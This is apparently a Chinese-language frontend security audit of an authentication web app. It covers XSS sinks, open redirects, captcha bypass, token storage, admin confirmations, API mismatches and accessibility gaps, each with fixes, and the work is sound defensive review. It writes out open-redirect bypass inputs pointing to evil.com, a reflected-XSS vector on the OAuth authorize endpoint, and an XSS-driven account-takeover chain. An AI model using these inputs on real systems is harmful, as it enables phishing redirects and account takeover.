- 问题: 前端入口没有 `helmet`（后端 server-json.js:32-36 有但只覆盖 API），因此登录页/后台可被任意站点 iframe 嵌套（点击劫持），XSS 无 CSP 兜底，跨站跳转时 `Referer` 会把 `/login?redirect=...` 全量外泄。
- 影响: S1-01/S1-02 的 XSS 因无 CSP 而无最后一道缓解；登录页可被 iframe 覆盖做点击劫持（诱导点击"授权/登录"）。
- 建议: 静态层加 `helmet({ contentSecurityPolicy: { directives: { scriptSrc: ["'self'", "'unsafe-inline'"], frameAncestors: ["'none'"] } }, referrerPolicy: { policy: 'same-origin' } })`；内联 `onclick` 清零后即可去掉 `'unsafe-inline'`。
- 证据:
```js
// server-frontend.js:16-24
app.use(express.static(path.join(__dirname, 'public')));
app.get('/', (req, res) => { res.sendFile(path.join(__dirname, 'public', 'index.html')); });
app.get('/login', (req, res) => { res.sendFile(path.join(__dirname, 'public', 'login.html')); });
// ← 无 helmet / 无 CSP / 无 X-Frame-Options
```

### [S3-10] index.html 编辑资料：邮箱无法清空、无格式校验，与注册/登录页校验策略不一致
- 位置: public/index.html:1021-1029
- 问题: `const email = $('edit-email').value.trim(); ... if (email) payload.email = email;` —— 空值**不发字段**，用户永远无法删除已绑定的邮箱（后端 `optional({checkFalsy:true})` 也无法区分"不改"与"清空"）。同时该输入框 `type=email` 之外没有任何格式校验，而 login.html:415 有正则、后端有 `isEmail()` —— 三处三套规则。
- 影响: 用户无法解绑邮箱（隐私诉求无法满足）；格式错误只能靠后端 400 + toast 兜底，提示滞后。
- 建议: 明确"清空邮箱"语义（后端支持 `email: null` 或专用 `DELETE`），前端加与后端一致的 `isEmail` 校验。
- 证据:
```js
// public/index.html:1025-1029
if (!nickname) { showToast('昵称不能为空', 'error'); return; }
if (nickname.length > 50) { showToast('昵称最多50字符', 'error'); return; }
const payload = { nickname };
if (email) payload.email = email;      // ← 空邮箱永不提交，无法解绑
```

### [S3-11] 所有页面直接 `res.json()` 不校验 `res.ok` / Content-Type：网关错误被压成"网络错误"
- 位置: public/login.html:424-436、:472-483、:509-522、:554-567；public/apps.html:55-60、:92-101；index 已基本正确（:707 判 `res.ok`）
- 问题: login/apps 只 `const data = await res.json()` 再看 `data.success`；若上游返回 502 HTML、413、或空体，`res.json()` 抛错 → 统一落到 `catch` 的"网络错误,请稍后重试"，丢掉了状态码与真实原因。后端 `requireCaptcha` 字段（middleware/security.js:58、:65）也被完全忽略。
- 影响: 真实故障（限流 429、服务重启、邮件服务挂了）对用户表现为同一个"网络错误"，用户只会反复重试；前端无法根据 `requireCaptcha` 自动刷新验证码。
- 建议: 统一 `apiFetch()`：先判 `res.ok` 与 `content-type`，429/400/401/403 分别给文案；读取 `data.requireCaptcha` 触发 `loadCaptcha()`。
- 证据:
```js
// public/login.html:424-434
const data = await res.json();      // ← 未判 res.ok / Content-Type
if (data.success) { ... } else { showMessage(data.message); sendCodeBtn.disabled = false; }
} catch (error) {
    showMessage('网络错误,请稍后重试');   // ← 502/429/非 JSON 全部压成这一句
```

### [S3-12] 可访问性缺口：label 未关联、页签是 div、弹窗无 dialog 语义与焦点管理、无 aria-live、可点击 div 不可键盘操作
- 位置: 明细见 §2.8
- 问题: 关键表单的 `<label>` 无 `for`（login.html:261、:298；admin.html:462；index.html:613、:623、:627、:639、:646、:653）；页签用 `<div class="tab">` 无 `role=tablist/tab`、不可键盘切换（login.html:214-218、admin.html:511-515、index.html:605-608）；两个 modal 无 `role="dialog"`/`aria-modal`、不处理 Esc、不锁焦点（index.html:590-665、admin.html:597-630）；`#toast`/`.message` 无 `aria-live`（index.html:587、login.html:220、admin.html:451）；`#avatar-preview` 是带 click 的 div，键盘/读屏无法触发上传（index.html:615、:931）。
- 影响: 键盘用户无法切换登录方式（页签）、读屏用户听不到错误提示、无法感知"上传头像"是可操作控件 —— 登录/改密/上传这三条主路径对无障碍用户不可达；也是 WCAG 2.1 A/AA 的硬性失败项。
- 建议: 页签改 `role=tablist` + `aria-selected` + 左右键；modal 补 `role="dialog" aria-modal="true"` + Esc + 焦点首尾循环；`label` 全部补 `for`/或包裹 input；`#toast`/`#message` 加 `role="status" aria-live="polite"`，错误用 `role="alert"`；头像预览改 `<button type="button">`。
- 证据:
```html
<!-- public/login.html:260-264（label 无 for，input 有 id 但未关联） -->
<label>图形验证码</label>
<div class="captcha-group" id="login-captcha">
    <span class="captcha-question" id="login-captcha-q">加载中...</span>
    <input type="number" id="login-captcha-a" placeholder="答案">
<!-- public/login.html:214-218（div 页签，无 role/无键盘） -->
<div class="tabs">
    <div class="tab active" data-tab="code">邮箱验证码</div>
```

## 2 专题分析

### 2.1 XSS 注入面矩阵（sink × 数据来源 × 当前可达性）

| # | sink | 位置 | 注入数据 | 该数据的写入方可信度 | 当前可达 |
|---|---|---|---|---|---|
| 1 | 模板字符串 → `innerHTML` | apps.html:70-80 | app_name/app_description/client_id/scope | **任何登录用户**可创建 OAuth 客户端（routes-json/clients.js:14，无 escape） | 不可（缺 token，S2-01）→ 修好即成存储型 XSS |
| 2 | 内联 `onclick` 字符串 | apps.html:79 | client_id | 同上 | 不可（同上） |
| 3 | 内联 `onerror` 中的 JS 字符串 | index.html:730 | nickname 首字母 | 写入侧已 `.escape()`，暂无法投递引号 | 条件可达（依赖 S2-09 的"错误抵消"） |
| 4 | `innerHTML` + `escapeHtml` | index.html:817-834、:842、:898、:950、:967 | app_name/描述/URL/昵称 | 已正确转义 | 安全 |
| 5 | `innerHTML` + `escapeHtml` | admin.html:858、:870-895、:968-999、:1044-1060、:1118-1125 | 用户/会话/日志字段 | 已正确转义（含 `l.details` 先 `JSON.stringify`） | 安全 |
| 6 | `textContent` / `showMessage` | login.html:374、index.html:683、admin.html:690 | 全部服务端 message | 安全（文本节点） | 安全 |
| 7 | `innerHTML` + `escapeHtml` 拼 URL 到 `src` | index.html:967 | 服务端返回 avatarUrl | 已转义；`javascript:` 在 img src 不执行 | 低风险 |
| 8 | `innerHTML` 无插值 | index.html:772-777、:790-796、apps.html:42-48 | 静态文案 | 安全 | 安全 |
| 9 | **（交叉标注，见下）** `getErrorPage(title, message)` 模板直插、无转义 | routes-json/oauth.js:55、:58 与定义 :358 | `redirect_uri` / `client_id` 查询参数 | **完全不可信（URL 可任意构造）** | **可达：反射型 XSS，立即生效（已由 audit/oauth-api.md 记为 S0-03）** |

结论: **唯一"未转义 + 数据来源不可信"的前端页面是 apps.html**（两条，S1-01/S1-02）；index 的正确转义被内联事件处理器这一处结构性反模式污染（S2-04）；admin 是四页中转义纪律最好的。存储侧 `.escape()` 让 index 的第 3 项暂时不可投递，但这是巧合而非设计（见 S2-09）。

> **交叉标注（与 audit/oauth-api.md 的 S0-03 指向同一处，已由 routes/OAuth 审计员升级为 S0，此处不重复计数）**：`GET /api/oauth/authorize?redirect_uri=<payload>` 在 `redirect_uri` 未通过白名单时，会把**原始入参**拼进 `getErrorPage()` 的 HTML 模板，而 `getErrorPage` 只做字符串插值、无任何转义（routes-json/oauth.js:58 与定义 :358）。因此一个普通链接即可在**统一认证域的授权端点上执行任意 JS**（无需登录，且 server-json.js:32-36 关闭了 CSP），杀伤力高于我 scope 内任一发现。从前端视角补充两点：① 该端点正是 login.html `redirect` 参数的合法目标（见 §2.3），修复 login 的开放重定向时必须保留它、不能让 `?` 后的查询串丢失；② 这类"服务端拼 HTML"与本报告 S1-01（客户端拼 HTML）是同一类错误在两端各写一遍，根治方式一致：输出侧转义 + CSP。

### 2.2 凭据与令牌存储 / 盗号链路

- **实际机制**：`session_token` + `refresh_token` 双 Cookie，`httpOnly:true`、`sameSite:'lax'`、`secure` 由 `COOKIE_SECURE` 控制（routes-json/auth.js:78-88）。前端不接触任何令牌 → **XSS 无法直接读 Cookie**，这点是好的。
- **唯一的存储型令牌**：apps.html 的 `localStorage.azapp_token` —— 无人写入（S2-01），一旦有人"为了让 apps.html 有数据"而补上 `localStorage.setItem('azapp_token', ...)`，就立刻把会话凭据放进 JS 可读区（`localStorage` 永不过期、同源任意脚本可读）；配合 S1-01 的 `innerHTML`，构成完整盗号链：`存储型 XSS → 读 localStorage token → 外带`。
- **sessionStorage**：admin.html 只存 `captcha_id`（非敏感，5 分钟过期），可接受。
- **XSS → 盗号的真实链路**（当前无需 token 就成立的部分）：apps.html 的 XSS 一旦触发，虽然读不到 HttpOnly Cookie，但**已在同源上下文内**，可直接 `fetch('/api/auth/password',{method:'PUT',...})` 改密、`fetch('/api/oauth/revoke-app')`、管理员身份下 `fetch('/api/admin/users/:id',{method:'DELETE'})` —— 即"无令牌窃取也能完成账号接管"，这比读 localStorage 更严重，也说明"Cookie 用 httpOnly 就安全"的假设在存储型 XSS 面前不成立。
- **缓解缺口**：无 CSP（S3-09）；`/api/auth/oauth/login` 会把 `sessionToken` 明文放进 JSON 响应（routes-json/auth.js:782-784），任何 XSS 都能顺手取一个长效令牌（此为后端问题，前端页面未使用该端点，特此交叉标注）。

### 2.3 开放重定向

- 唯一入口：login.html:315-325 的 `redirect` 查询参数，作用于 3 处登录成功跳转（:475、:512、:557）。
- 绕过用例：`/login?redirect=//evil.com`、`/login?redirect=/\evil.com`、`/login?redirect=/\/evil.com`（后两者在部分浏览器归一化为跨站）。
- 不可利用的相邻路径（已核对）：`redirect=/api/oauth/authorize?...` 由后端按客户端白名单校验 `redirect_uri`（routes-json/oauth.js:42-88），不能借此外带 code；`javascript:` 因 `startsWith('/')` 而不成立。
- 传播放大器：apps.html:47 会生成 `/login?redirect=/apps.html`；若未来加入"登录后回到上一页"（`document.referrer`），需一并过滤。

### 2.4 验证码与客户端校验的真实性（"可绕过 / 是否误导用户"）

| 校验 | 前端 | 后端 | 真实结论 |
|---|---|---|---|
| 数学验证码 | login.html:387-397 拉题、:494 判空；admin.html:701-708 拉题、:778 `Number()` | `captchaMiddleware` 强制 `captchaId`+`captchaAnswer`（security.js:52-69），答案内存比对、3 次作废、5 分钟过期（utils/captcha.js:65-84） | **服务端强制，不可简单绕过**；但 admin.html 的空值→`0` 旁路成立（S2-02）；内存存储导致多实例/重启即失效（后端问题，交叉标注） |
| 密码强度（≥8 位含字母数字） | login.html:535-536；index.html:1065-1066；admin.html:939 | 同规则（routes-json/auth.js:140-141、:596-597） | 一致，服务端强制 |
| 账号格式（3-50、字母数字下划线） | login.html:533-534 | routes-json/auth.js:138-139 | 一致 |
| 邮箱格式 | login.html:415 有正则；**index.html:1029 无** | `isEmail()`（:144、:551） | 前端不一致，服务端兜底 |
| 文件类型/大小（2MB、jpeg/png/gif/webp） | index.html:939-946 | multer 限制（routes-json/auth.js:493-507） | 服务端强制（前端校验仅是体验） |
| 昵称长度 | index.html:1026（50） | `isLength({max:50})`（:142、:549） | 一致，且双端重复实现 |

- 误导性文案：login.html 的"验证码已发送到您的邮箱"直接复用后端 `data.message`（:426），真实可信；但 `catch` 一律显示"网络错误,请稍后重试"（:434、:481、:519、:564），会掩盖"邮件服务未配置（500 邮件发送失败）""频率限制"等真实原因 —— 属 S3-11。
- 唯一"只有客户端"的判断是 `newPassword === currentPassword`（index.html:1067 与后端 :598 双份），其余均服务端复验。**结论：不存在"校验只在客户端"的严重误导**，风险集中在 admin 验证码 `Number('')` 旁路。

### 2.5 重复逻辑量化与合并建议（含"双登录页"结论修正）

**先修正任务前提**：`index.html` 内**没有**任何登录/注册逻辑 —— 全文件 grep `/api/auth/(login|register|send-code|login-with-code|captcha)` 命中 0 次（index 只调 `/check`、`/profile`、`/password`、`/avatar`、`/logout`、`/oauth/my-apps`、`/oauth/revoke-app`）。因此"index 与 login 两份登录逻辑重复"= **0 行**。
**真正的双登录页是 login.html 与 admin.html**：两者各自实现"账号+密码+数学验证码"登录，逻辑同构。

| 重复块 | login.html | index.html | admin.html | apps.html | 合计 | 合并后 | 可删 |
|---|---|---|---|---|---|---|---|
| `escapeHtml` | 380-382 (3) | 688-690 (3) | 636-641 (6) | — | 12 | 6 | 6 |
| 密码显隐 toggle | 355-366 (12) | 1007-1018 (12) | — | — | 24 | 10 | 14 |
| 页签切换 | 342-352 (11) | 995-997 (3) | 826-837 (12) | — | 26 | 12 | 14 |
| 验证码 加载/刷新 | 385-409 (25) | — | 699-708+803 (11) | — | 36 | 18 | 18 |
| 登录提交（含 captcha） | 487-523 (37) | — | 758-801 (44) | — | 81 | 45 | 36 |
| toast / message | 368-378 (11) | 682-686 (5) | 687-694 (8) | — | 24 | 12 | 12 |
| `formatDate` | — | 692-702 (11) | 643-649 (7) | — | 18 | 8 | 10 |
| 授权应用抓取+渲染 | — | 763-837 (75) | — | 39-81 (43) | 118 | 55 | 63 |
| **合计** | | | | | **339** | **166** | **173** |

- **可删 ≈ 173 行**（占现存内联 JS 1306 行的 13%），新增共享文件 `public/js/auth-ui.js` ≈ 120-140 行 → **净减约 40 行**，但 4 份副本变 1 份。
- 合并后脚本量：index 437 → ~365；login 271 → ~150；admin 530 → ~400；apps 68 → **0（整页下线，见 S3-01）**。总量 1306 → ~915（−30%）。
- 合并顺序建议（低风险 → 高风险）：① `escapeHtml`/`formatDate`/`showToast`（纯函数，先统一语义，顺带修 S2-09 的输出侧）→ ② `apiFetch`（统一 `res.ok`/401/403/`requireCaptcha`，一次修掉 S2-07/S3-11）→ ③ `initTabs`/`initPasswordToggle`/`loadCaptcha`（交互，改完即可删 30+ 行）→ ④ `renderAppCard`（删掉 apps.html 整页，同时消灭 S1-01/S1-02/S2-01）→ ⑤ 登录表单模块（login 与 admin 共用，消除"`Number()` vs `String()`"这类漂移，即 S2-02）。
- 副产品：合并后 4 页只剩一处 `escapeHtml` 语义，S2-04 这类"三份实现语义不同"的坑不再产生。

### 2.6 admin 写操作：二次确认 / 错误处理矩阵

| 操作 | 入口 | 二次确认 | 失败处理 | 会话过期表现 | 评价 |
|---|---|---|---|---|---|
| 封禁 `PUT /users/:id/status` | :888 | ✅ confirm（:906） | ✅ toast(e.message) | toast"未登录"，表格旧数据 | 可接受 |
| 解封 | :889 | ❌ 无 | ✅ toast | 同上 | 低危（可逆） |
| 解锁 | :890 | ❌ 无 | ✅ toast | 同上 | 低危 |
| 重置密码 `POST /users/:id/reset-password` | :891 | ⚠️ 仅 `prompt()`，无目标回显 | ✅ toast | 同上 | **S2-06** |
| 删除用户 `DELETE /users/:id` | :892 | ✅✅ 双 confirm（:953-954） | ✅ toast | 同上 | 标准做法 |
| 吊销会话 `POST /sessions/:id/revoke` | :989、:1059 | ❌ **无** | ✅ toast | 同上 | **S2-06**（单击即断线） |
| 登出 | :485 | ❌ 无（惯例可接受） | ✅ 空 catch（:805） | — | 可接受 |
| 批量吊销用户会话（后端存在） | — | — | — | — | 前端**未实现**该接口（`:377` 路由无 UI），功能缺口 |

- 覆盖缺口：`POST /api/admin/users/:id/revoke-sessions`（routes-json/admin.js:377）在前端完全无入口；`user.status` 与 `locked_until` 的解锁按钮只在锁定中出现（:890），状态刷新依赖整表重载。
- 错误处理共性：所有失败都是 `toast(e.message)` —— 文案直接来自后端（`用户不存在`/`未登录`/`服务器错误`），管理员无法区分"操作没生效"与"操作生效但列表没刷新"（失败分支不重载列表，成功分支才重载）。

### 2.7 与后端字段 / 错误码一致性对照

| 前端调用（页面:行） | 前端期望 | 后端实现 | 结论 |
|---|---|---|---|
| `GET /api/oauth/my-apps`（index:766） | `data.data.apps[]` | `{success,data:{apps}}`（oauth.js:301-309） | ✅ 一致 |
| `GET /api/oauth/my-apps`（apps:52-57） | `data.data` 当数组 | 同上 | ❌ **S2-01** |
| `POST /api/oauth/revoke-app`（index:857 / apps:87） | `{success,message}` | 一致，但附带注销全会话（oauth.js:340-348） | ⚠️ **S2-05** 契约未告知 |
| `GET /api/auth/check`（index:706） | `data.data.user` | 一致（auth.js:709-720） | ✅ |
| `GET /api/auth/profile`（admin:734） | `data.data.user` | 一致（:477-488） | ✅ |
| `PUT /api/auth/profile`（index:1034） | `{nickname,email}` | 一致，但 `nickname.escape()` 入库（:549） | ⚠️ **S2-09** |
| `PUT /api/auth/password`（index:1073） | `{currentPassword,newPassword}` | 一致（:594-649） | ✅ 字段；⚠️ 日志 action=`change_password`，前端筛 `password_change`（S2-03） |
| `POST /api/auth/avatar`（index:958） | `data.data.avatarUrl`，字段名 `avatar` | 一致（:493-543，`avatarUpload.single('avatar')`）；**仅 routes-json 有** | ⚠️ **S2-10** |
| `GET /api/auth/captcha`（login:387 / admin:701） | `data.data.{captchaId,question}` | 一致（:127-130）；**routes/auth.js 与 routes-sqlite 无此路由** | ❌ **S2-10** |
| `POST /api/auth/login`（login:499 / admin:773） | `{account,password,captchaId,captchaAnswer}` | 一致（:196-206）；类型要求宽松（`==null` 判空） | ⚠️ **S2-02** |
| `POST /api/auth/register`（login:543） | `{account,password,nickname,email,captchaId,captchaAnswer}` | 一致（:135-145） | ✅ |
| `POST /api/auth/send-code`（login:419） | `{email}` → `data.message` | 一致（:305-347） | ✅ |
| `POST /api/auth/login-with-code`（login:466） | `{email,code,nickname}` | 一致（:357-362） | ✅ |
| `POST /api/auth/logout`（index:882 / admin:805） | 忽略响应 | 一致 | ✅ |
| `POST /api/auth/refresh` | **前端从未调用** | 已实现（:654-704） | ❌ **S2-08** |
| `GET /api/admin/stats`（admin:729/820） | `totalUsers/todayRegisters/totalSessions/totalLogs` | 一致（admin.js:70-79） | ✅ |
| `GET /api/admin/users`（admin:853） | `data.list/total`；字段 `nickname/account/email/status/role/locked_until/failed_login_count/avatar_url/created_at/updated_at` | 一致（adminUserView，admin.js:17-32） | ✅ |
| `GET /api/admin/users/:id`（admin:965） | `{user,sessions,logs}`；session 项 `id/device_info/ip_address/site/created_at` | 一致（:134-151） | ✅ |
| `GET /api/admin/sessions`（admin:1040） | 需要 `avatar_url` | **未返回** | ⚠️ **S3-04** |
| `GET /api/admin/logs`（admin:1114） | `action_label` + `page/pageSize/action` | 一致（:404-434）；字典过期 | ❌ **S2-03/S3-05** |
| `POST /api/admin/sessions/:id/revoke`（admin:1020） | `{success}` | 一致（:350-371） | ✅ |
| 错误码使用 | 仅 index:707 检查 `res.ok`；login/apps 只看 `data.success` | 后端 400/401/403/413/429/500 均带 `{success:false,message}` | ⚠️ **S3-11**；`requireCaptcha` 字段被忽略 |

### 2.8 可访问性缺口清单（按影响排序）

| # | 缺口 | 位置 | 后果 |
|---|---|---|---|
| 1 | 页签为 `<div class="tab">`，无 `role=tablist/tab`、无 `aria-selected`、无方向键 | login.html:214-218、admin.html:511-515、index.html:605-608 | 键盘/读屏用户**无法切换**登录方式、无法切换后台面板与资料/改密页签 |
| 2 | 弹窗无 `role="dialog"`/`aria-modal`、无 Esc、无焦点陷阱、关闭后焦点不回归 | index.html:590-665、admin.html:597-630 | 读屏用户不会被告知进入弹窗；Tab 会跑到背景内容；Esc 无效 |
| 3 | 关键 `<label>` 无 `for` | login.html:261（图形验证码）、:298；admin.html:462；index.html:613、:623、:627、:639、:646、:653 | 点击标签不聚焦、读屏无法关联"答案/头像/昵称/邮箱/密码"字段名 |
| 4 | `#toast` / `.message` 无 `aria-live` | index.html:587、login.html:220、admin.html:451 | 所有登录/保存/失败反馈对读屏用户不可见（等于静默失败） |
| 5 | 可点击 `div`（头像预览）不可键盘操作、无 role | index.html:615、:931 | 键盘用户**无法上传头像**（主功能不可达） |
| 6 | 无 `<main>`/跳转链接/skip-link；导航用 `<nav>` 但正文无 landmark | index.html:545-584、admin.html:478-593 | 读屏用户需逐节点穿越导航才能到内容 |
| 7 | 表格 `<th>` 无 `scope`、无 `<caption>` | admin.html:529-541、:549-561、:577-590 | 复杂表格（6-7 列）读屏难以建立行列关联 |
| 8 | 输入框仅靠 `placeholder` 表达约束（"3-50位,字母数字下划线""至少8位,含字母和数字"） | login.html:276、:282 | 输入后提示消失，认知障碍用户失去约束信息 |
| 9 | 验证码 `↻` 按钮仅 `title`，无可见/可读标签 | login.html:265、:302、admin.html:466 | 移动端无 hover，读屏可能读作"↻" |
| 10 | 文字对比度：`#9a9a9a` 于 `#fff`（约 2.8:1）、`#94a3b8` 于 `#f8fafc` | apps.html:19、:22、index.html:15、:250 | 低于 WCAG AA 4.5:1 |

## 3 缺口（结构性）

1. **无共享前端运行时**：4 个页面各自复制工具函数与交互（§2.5，173 行可删），直接导致 S1-01（apps 独缺 escapeHtml）与 S2-02（两页验证码类型不一致）。
2. **无统一请求层**：index 手写 `fetch` 判 `res.ok`，login/apps 只看 `data.success`，admin 自建 `api()` 且不处理 401 → 同一后端契约四套消费方式（S2-07/S3-11）。
3. **无前端鉴权统一入口**：cookie 版（index/admin）、Bearer 版（apps）并存，且 Bearer 版无任何写入点（S2-01）。
4. **无共享错误码映射**：后端 `{success,message,requireCaptcha}` 与 HTTP 状态双轨，前端只用其中一半。
5. **无 CSP/安全头**（S3-09），使所有内联脚本/内联事件成为永久约束。
6. **无前端测试**：`package.json` 的 test 只跑 HTTP 级（test/*.js），页面无任何 DOM 级断言 → apps.html 这种"整页跑不通"的缺陷能长期存活。建议至少加一个 `test/ui-smoke.js`（断言 4 页无 `onclick=` 内联拼接、`localStorage` 零命中、`getRedirectUrl('//evil.com') === '/'`）。
7. **未实现的 UI**：`POST /api/admin/users/:id/revoke-sessions` 无入口；`GET /api/auth/refresh` 无调用；`/apps.html` 无入口（S3-01）。

## 4 逐文件备注（职责 / 可疑点 / 是否死代码）

- **public/index.html** — 个人中心：资料卡、编辑资料/改密弹窗、授权应用内联列表、撤销确认弹窗、头像上传。可疑：`onerror` 内联 JS 拼接（S2-04）、撤销授权静默登出（S2-05）、从不 refresh（S2-08）、邮箱无法清空（S3-10）、label/modal 无障碍（S3-12）。**在用**，是 `/` 的实际入口（server-frontend.js:19-21）。
- **public/login.html** — 登录/注册三页签（邮箱验证码 / 密码 / 注册）+ 数学验证码 + 60 秒倒计时 + `redirect` 跳转。可疑：`//evil.com` 开放重定向（S1-03）、硬依赖 `/captcha`（S2-10）、`res.ok` 不判（S3-11）、无 refresh（S2-08）。**在用**（`/login`）。
- **public/admin.html** — 管理员后台：登录视图 + 统计卡 + 用户/会话/日志三面板 + 用户详情弹窗 + 分页。可疑：空验证码 `Number('')`（S2-02）、日志筛选 action 错位（S2-03）、401 不跳登录（S2-07）、吊销/重置密码缺确认（S2-06）、stats 空 catch（S3-06）、先登录后验权（S3-07）、会话无头像（S3-04）。**在用**（`/admin.html` 静态可达，鉴权由 `/api/admin/*` 服务端强制，仅暴露登录界面本身）。
- **public/apps.html** — 已授权应用列表 + 取消授权。可疑：全字段无转义（S1-01）、`client_id` 拼内联 `onclick`（S1-02）、`azapp_token` 无写入 + 响应形状取错（S2-01）、`alert` 吞错（S3-03）、emoji 首字（S3-02）、无入口（S3-01）。**死代码**（无入口 + 逻辑不可达，68 行内联 JS 全不可用）。

### 未发现项（正面确认，逐条核对）

- **硬编码 API 基址**：无。API 基址是相对路径 `'/api/auth'`（login:311、index:668）、`'/api/oauth'`（index:669）、字面量 `'/api/oauth/my-apps'`（apps:52）、`'/api/admin/...'`（admin），**没有任何域名/IP 硬编码**，跨环境安全（但同一基址重复声明 4 处，属 §2.5 的重复项）。
- **默认账号 / 密码 / 测试数据**：4 个页面内**均无**（无 `admin/admin`、无 `test@`、无预填 `value=`）。管理员身份来自 `ADMIN_ACCOUNTS` 环境变量（middleware/admin-auth.js），不在页面暴露。
- **令牌写入 localStorage/sessionStorage**：无写入点（`azapp_token` 仅 2 处读取），会话为 HttpOnly Cookie（无 XSS→直读 Cookie 的路径）；管理后台仅 `captcha_id` 入 `sessionStorage`（非敏感）。
- **`document.write` / `eval` / `new Function`**：4 页零命中。
- **`innerHTML` 直接拼接未加引号的外部 URL 到 `href`**：无（链接仅 `/login`、`/apps.html`、`/` 等常量）。

---

### 统计

| 级别 | 数量 | 编号 |
|---|---|---|
| S0 阻断 | 0 | — |
| S1 高 | 3 | S1-01 ~ S1-03 |
| S2 中 | 10 | S2-01 ~ S2-10 |
| S3 低 | 12 | S3-01 ~ S3-12 |
| 合计 | 25 | — |

**双登录页重复行数估计**：`index.html` 与 `login.html` 之间登录/注册逻辑重复 = **0 行**（index 无登录代码，已 grep 验证）。真正的重复是 `login.html` ↔ `admin.html`（登录提交 81 行 + 验证码 36 行 + 页签 26 行 ≈ 118 行同构代码），加上四页共享工具与授权应用渲染，**可删约 173 行**，新增共享 `auth-ui.js` 约 120-140 行，净减约 40 行、脚本总量 1306 → ~915（−30%）。

修复优先级建议：
1. **S1-01 + S1-02 + S2-01 同批修**（apps.html 三合一：补 escapeHtml、`data-*`+事件委托、改 cookie 鉴权与 `data.data.apps`）—— 否则单独修任一都会放出或掩盖另两个。
2. **S1-03**（login.html `getRedirectUrl` 同源校验，约 5 行，止血开放重定向）。
3. **S2-02**（admin 验证码判空，前端 1 行 + 后端 1 行）。
4. **S2-07 + S2-08**（统一 `apiFetch`：401→refresh→失败跳登录），一次消除"后台静默失效"与"7 天必掉线"。
5. **S2-03 + S3-05**（action 字典单一来源，后端下发）。
6. **S2-05 / S2-06**（UI 契约与确认弹窗，纯前端可独立完成）。
7. **§2.5 合并重构**（可删 173 行，顺带消解 S3-08/S3-09 的一半成因）→ 最后处理 **S3-09/CSP** 与 **S3-12/无障碍**（需配合内联事件清零与样式调整，属专项改造）。
